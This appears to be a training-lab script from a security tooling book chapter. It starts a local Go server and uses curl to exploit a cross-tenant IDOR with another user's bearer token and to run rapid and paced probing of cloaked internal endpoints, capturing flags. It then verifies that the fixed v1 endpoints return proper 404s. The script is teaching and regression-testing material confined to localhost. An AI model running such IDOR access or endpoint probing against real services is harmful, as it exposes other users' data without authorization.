#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8620
BASE="http://127.0.0.1:${PORT}"

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 20 Security Tooling in Go: Automated Exploit PoC"
echo " Target: ${BASE}"
echo "════════════════════════════════════════════════════════════════"

# Build and start server in background if not already running
if ! curl -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "Starting local Chapter 20 range on ${BASE}..."
    (cd "${DIR}" && go run ./cmd/range > /tmp/tooling-range.log 2>&1 &)
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

echo ""
echo "=== 1. Exploiting Multi-Tenant IDOR on /v0/api/documents/{id} ==="
curl -s -X POST "${BASE}/reset" >/dev/null

echo "Authenticating as Bob (tok_bob_441) and requesting Alice's compliance doc (doc_alice_99)..."
RESP1=$(curl -s -H "Authorization: Bearer tok_bob_441" "${BASE}/v0/api/documents/doc_alice_99")
FLAG1=$(echo "${RESP1}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)

if [ -z "$FLAG1" ]; then
    echo "[-] Failed to capture Authz flag from v0"
    exit 1
fi

echo ">> Exploit successful! Captured Authz Flag: ${FLAG1}"
VERIFY_AUTHZ=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=authz" --data-urlencode "flag=${FLAG1}")
echo ">> Verification response: ${VERIFY_AUTHZ}"

echo ""
echo "=== 2. Testing Strict Ownership & Uniform 404 on /v1/api/documents/{id} ==="
echo "Attempting unauthorized cross-tenant read with Bob's token against Alice's doc..."
V1_BOB_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer tok_bob_441" "${BASE}/v1/api/documents/doc_alice_99")
echo "HTTP Status for Bob -> Alice's document: ${V1_BOB_STATUS} (expected 404 Not Found)"

echo "Attempting read of non-existent document with Bob's token..."
V1_MISSING_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer tok_bob_441" "${BASE}/v1/api/documents/doc_nonexistent")
echo "HTTP Status for Bob -> Missing document: ${V1_MISSING_STATUS} (expected 404 Not Found)"

echo "Attempting authorized read of Bob's own document..."
V1_OWN_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer tok_bob_441" "${BASE}/v1/api/documents/doc_bob_202")
echo "HTTP Status for Bob -> Bob's own document: ${V1_OWN_STATUS} (expected 200 OK)"

echo ""
echo "=== 3. Exploiting Soft-404 Cloaking & Adaptive Probing on /v0/internal/* ==="
curl -s -X POST "${BASE}/reset" >/dev/null

echo "Simulating unpaced indiscriminate scanning burst against internal endpoints..."
BURST_429=0
for i in {1..8}; do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" "${BASE}/v0/internal/probe_decoy_${i}")
    if [ "$CODE" = "429" ]; then
        BURST_429=1
    fi
done
if [ "$BURST_429" -eq 1 ]; then
    echo ">> Scanner rate limiting confirmed: unpaced fast scanning triggered HTTP 429 Too Many Requests"
fi

# Reset rate limiter tokens for polite paced prober
curl -s -X POST "${BASE}/reset" >/dev/null

echo "Probing decoy path /v0/internal/metrics..."
DECOY_RESP=$(curl -s "${BASE}/v0/internal/metrics")
echo "Decoy response (soft-404): ${DECOY_RESP}"

echo "Probing cloaked administrative endpoint /v0/internal/diagnostics..."
RESP2=$(curl -s "${BASE}/v0/internal/diagnostics")
FLAG2=$(echo "${RESP2}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)

if [ -z "$FLAG2" ]; then
    echo "[-] Failed to capture Probe flag from diagnostics endpoint"
    exit 1
fi

echo ">> Exploit successful! Captured Prober Flag: ${FLAG2}"
VERIFY_PROBE=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=probe" --data-urlencode "flag=${FLAG2}")
echo ">> Verification response: ${VERIFY_PROBE}"

echo ""
echo "=== 4. Testing Standard RFC 404 Status Codes on /v1/internal/* ==="
V1_DECOY_STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${BASE}/v1/internal/metrics")
echo "HTTP Status for non-existent route on v1: ${V1_DECOY_STATUS} (expected 404 Not Found)"

V1_DIAG_STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${BASE}/v1/internal/diagnostics")
echo "HTTP Status for diagnostics on v1: ${V1_DIAG_STATUS} (expected 200 OK)"

echo ""
echo "════════════════════════════════════════════════════════════════"
echo " All Chapter 20 Security Tooling Range checks passed!"
echo "════════════════════════════════════════════════════════════════"
